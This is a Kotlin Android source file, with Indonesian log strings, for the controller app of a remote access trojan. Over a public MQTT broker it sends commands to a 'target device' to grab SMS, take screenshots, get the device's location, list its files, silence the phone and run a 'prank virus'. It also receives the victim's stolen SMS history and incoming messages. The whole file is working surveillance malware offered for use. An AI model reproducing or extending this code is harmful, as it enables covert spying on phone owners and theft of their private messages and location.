package com.example.controller

import android.os.Bundle
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.cardview.widget.CardView
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence

class MainActivity : AppCompatActivity() {
    private lateinit var mqttClient: MqttClient
    private lateinit var tvLog: TextView
    private lateinit var tvTargetDevice: TextView
    private var targetDevice = ""
    private val broker = "tcp://broker.hivemq.com:1883"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        tvLog = findViewById(R.id.tv_log)
        tvTargetDevice = findViewById(R.id.tv_target_device)

        connect()

        fun sendCmd(c: String) {
            if (targetDevice.isNotEmpty()) {
                try {
                    if (mqttClient.isConnected) {
                        mqttClient.publish("rat/command/$targetDevice", MqttMessage(c.toByteArray()))
                        tvLog.append("\n> Mengirim perintah: $c")
                    } else {
                        tvLog.append("\n> Gagal: Controller Offline")
                        connect() // Nyoba konek ulang
                    }
                } catch (e: Exception) { tvLog.append("\n> Error: ${e.message}") }
            } else { tvLog.append("\n> Target belum terdeteksi") }
        }

        findViewById<CardView>(R.id.card_sms).setOnClickListener { sendCmd("get_sms") }
        findViewById<CardView>(R.id.card_lock).setOnClickListener { sendCmd("get_device_info") }
        findViewById<CardView>(R.id.card_block).setOnClickListener { sendCmd("silent_mode") }
        findViewById<CardView>(R.id.card_screenshot).setOnClickListener { sendCmd("screenshot") }
        findViewById<CardView>(R.id.card_prank).setOnClickListener { sendCmd("prank_virus") }
        findViewById<CardView>(R.id.card_ilock).setOnClickListener { sendCmd("list_files") }
        findViewById<CardView>(R.id.card_location).setOnClickListener { sendCmd("get_location") }
        findViewById<CardView>(R.id.card_keylog).setOnClickListener { sendCmd("list_files") }
    }

    private fun connect() {
        try {
            mqttClient = MqttClient(broker, "controller_${System.currentTimeMillis()}", MemoryPersistence())
            val options = MqttConnectOptions().apply { 
                isAutomaticReconnect = true
                isCleanSession = true
                connectionTimeout = 10 
            }
            mqttClient.connect(options)
            
            runOnUiThread { tvLog.text = "Terkonek ke server. Mencari device..." }

            mqttClient.subscribe("rat/online") { _, msg ->
                val newDevice = String(msg.payload)
                if (targetDevice.isEmpty() || targetDevice != newDevice) {
                    targetDevice = newDevice
                    runOnUiThread {
                        tvTargetDevice.text = "Target Device: $targetDevice"
                        tvLog.append("\n[+] Device terdeteksi: $targetDevice")
                        
                        try {
                            mqttClient.subscribe("rat/smshistory/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[SMS] ${String(m.payload)}") } }
                            mqttClient.subscribe("rat/sms/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[NEW SMS] ${String(m.payload)}") } }
                            mqttClient.subscribe("rat/status/$targetDevice") { _, m -> runOnUiThread { tvLog.append("\n[STATUS] ${String(m.payload)}") } }
                        } catch (e: Exception) {}
                    }
                }
            }
        } catch (e: Exception) {
            runOnUiThread { tvLog.text = "Gagal konek: ${e.message}. Coba lagi 5 detik..." }
            android.os.Handler(mainLooper).postDelayed({ connect() }, 5000)
        }
    }
}
